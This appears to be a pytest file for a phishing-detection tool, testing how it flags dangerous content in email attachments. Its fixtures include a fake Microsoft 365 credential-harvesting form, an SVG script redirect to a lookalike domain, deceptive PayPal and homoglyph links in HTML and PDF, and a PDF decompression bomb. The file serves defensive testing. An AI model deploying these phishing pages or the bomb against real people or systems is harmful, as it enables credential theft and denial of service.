"""Links, forms and redirects inside HTML, SVG and PDF attachments."""

import time
import zlib

import pytest

from phishcheck import analyze

from conftest import ids, make_message


def with_attachment(name, data, ctype="application/octet-stream"):
    return make_message(text="Please see the attached document.", attachments=[(name, data, ctype)])


def pdf_with_link(uri: bytes, compressed=False, hex_form=False) -> bytes:
    value = b"<" + uri.hex().encode() + b">" if hex_form else b"(" + uri + b")"
    annot = b"<< /Type /Annot /Subtype /Link /A << /S /URI /URI " + value + b" >> >>"
    if compressed:
        stream = zlib.compress(annot)
        return (b"%PDF-1.7\n1 0 obj << /Type /ObjStm /Filter /FlateDecode /Length "
                + str(len(stream)).encode() + b" >>\nstream\n" + stream + b"\nendstream\nendobj\n%%EOF")
    return b"%PDF-1.7\n1 0 obj " + annot + b" endobj\n%%EOF"


def test_html_attachment_with_login_form():
    page = b"<html><body><h1>Microsoft 365</h1><form action='https://collect.example/p'>" \
           b"<input name=email><input type=password name=pw></form></body></html>"
    r = analyze(with_attachment("Remittance.html", page, "text/html"))
    assert "attachments.login_form" in ids(r)
    assert r.level == "high_risk"


def test_svg_attachment_with_script_redirect():
    svg = b"<svg xmlns='http://www.w3.org/2000/svg'><script>window.location='https://rnicrosoft-login.top/a'</script></svg>"
    r = analyze(with_attachment("voicemail.svg", svg, "image/svg+xml"))
    assert {"attachments.script_redirect", "lookalike.homoglyph"} <= ids(r)


def test_deceptive_link_inside_html_attachment():
    page = b"<html><body><a href='https://paypal.com.verify-account.top/'>https://www.paypal.com</a></body></html>"
    r = analyze(with_attachment("statement.html", page, "text/html"))
    assert "links.text_mismatch" in ids(r)


@pytest.mark.parametrize("compressed, hex_form", [(False, False), (True, False), (False, True)])
def test_pdf_links_are_checked(compressed, hex_form):
    pdf = pdf_with_link(b"https://micros0ft-login.top/auth", compressed=compressed, hex_form=hex_form)
    r = analyze(with_attachment("Salary_Review.pdf", pdf, "application/pdf"))
    assert "lookalike.homoglyph" in ids(r)


def test_ordinary_pdf_link_is_fine():
    pdf = pdf_with_link(b"https://www.ird.govt.nz/income-tax")
    r = analyze(with_attachment("Tax_summary.pdf", pdf, "application/pdf"))
    assert r.level == "no_red_flags_found"


def test_pdf_decompression_is_bounded():
    bomb = zlib.compress(b"\x00" * (200 * 1024 * 1024), 9)  # 200 MB of zeros, ~200 KB compressed
    pdf = b"%PDF-1.7\n" + b"".join(b"1 0 obj << /Filter /FlateDecode >>\nstream\n" + bomb + b"\nendstream\n" for _ in range(3))
    start = time.monotonic()
    analyze(with_attachment("big.pdf", pdf, "application/pdf"))
    assert time.monotonic() - start < 5
